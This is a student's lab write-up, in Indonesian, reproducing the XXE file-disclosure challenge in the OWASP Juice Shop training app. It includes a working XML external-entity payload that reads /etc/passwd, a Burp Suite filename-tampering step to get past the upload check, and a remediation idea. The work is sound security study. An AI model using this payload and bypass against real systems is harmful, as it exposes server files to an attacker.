# Proposal Deep Dive — Rafael Deven Ang (245150200111024)

| Item | Isi |
|---|---|
| Challenge | XXE Data Access (`xxeFileDisclosureChallenge`) |
| Kategori Juice Shop | Security Misconfiguration |
| OWASP Top 10:2021 | A05 — Primary  |
| Tingkat | ★3 |
| Danger Zone | ya (bila ya: dijalankan dengan NODE_ENV=unsafe) |
| Tautan konfirmasi | <tautan komentar di Issue kelas> |

## Catatan awal
xxe data acces adalah kerentanan dimana data di server dapat terjadi leak ketika bad actor berhasil mengupload payload xml. kerentanan ini fokus pada xml parsing yang kurang aman secara konfigurasi default ,dan perlu diberi guardrails.

## Reproduksi eksploit
1. Siapkan burpsuite browser dan buka halaman complain
2. Buat payload xml yang berisi akses ke file:///etc/passwd, yaitu — payload: 


    ```xml
    <?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE foo [
    <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
    ]>
    <trades>
    <metadata>
        <trader>
        <foo>&xxe;</foo>
        <!-- ds-245150200111024 -->
        </trader>
    </metadata>
    </trades>
    ```
3. namakan payload.xml.zip
4. upload xml.zip sebagai file complaint

bukti : 'bukti/burp-suite-upload.png'

![burp suite download](bukti/burp-suite-upload.png)



5. nyalakan interupt dari burp suite

6. edit http message, ubah nama agar berakhir dengan .xml, hapus bagian extension .zip.

bukti : 'bukti/burp-suite-tamper.png' 

![burp suite tamper payload.xml.zip to payload.xml](bukti/burp-suite-tamper.png)


7. forward di burp suite
bukti (dengan jam) : bukti/burp-suite-http-payload-and-result.png

![alt text](bukti/burp-suite-http-payload-and-result.png)


8. curl untuk membuktikan keberhasilan


hasil curl :

```bash
crimson@Crimson:/mnt/c/Users/rafae$  curl -s "http://localhost:3000/api/Challenges/?key=xxeFileDisclosureChallenge" | grep -o '"solved":[a-z]*'
"solved":true
```

![alt text](bukti/curl-cummand-and-result.png)


## Dugaan lokasi kode
- `app\routes\fileUpload.ts:80` — handleXmlUpload/fileUpload, karena di method tersebut file xml di handle, dan di line 80 xml diparse. ditrace berdasarkan kata kunci xxeFileDisclosureChallenge menggunakan fitur search di vscode.



## Rencana deep dive (CB2)
- Pertanyaan yang ingin dijawab: <mis. mengapa filter X bisa dilewati?>

hal ini karena xml langung parse input user yang tidak di sanitasi , dimana secara default xml parser diperbolehkan untuk Entity Resulution , dimana bisa mengambil file:///etc/passwd , ketika xml meminta di <!ENTITY xxe SYSTEM "file:///etc/passwd">

oleh karena itu kita perlu mematikan fitur Entity Resolution 

---
Dikerjakan oleh Rafael Deven Ang (245150200111024) — WM ds-245150200111024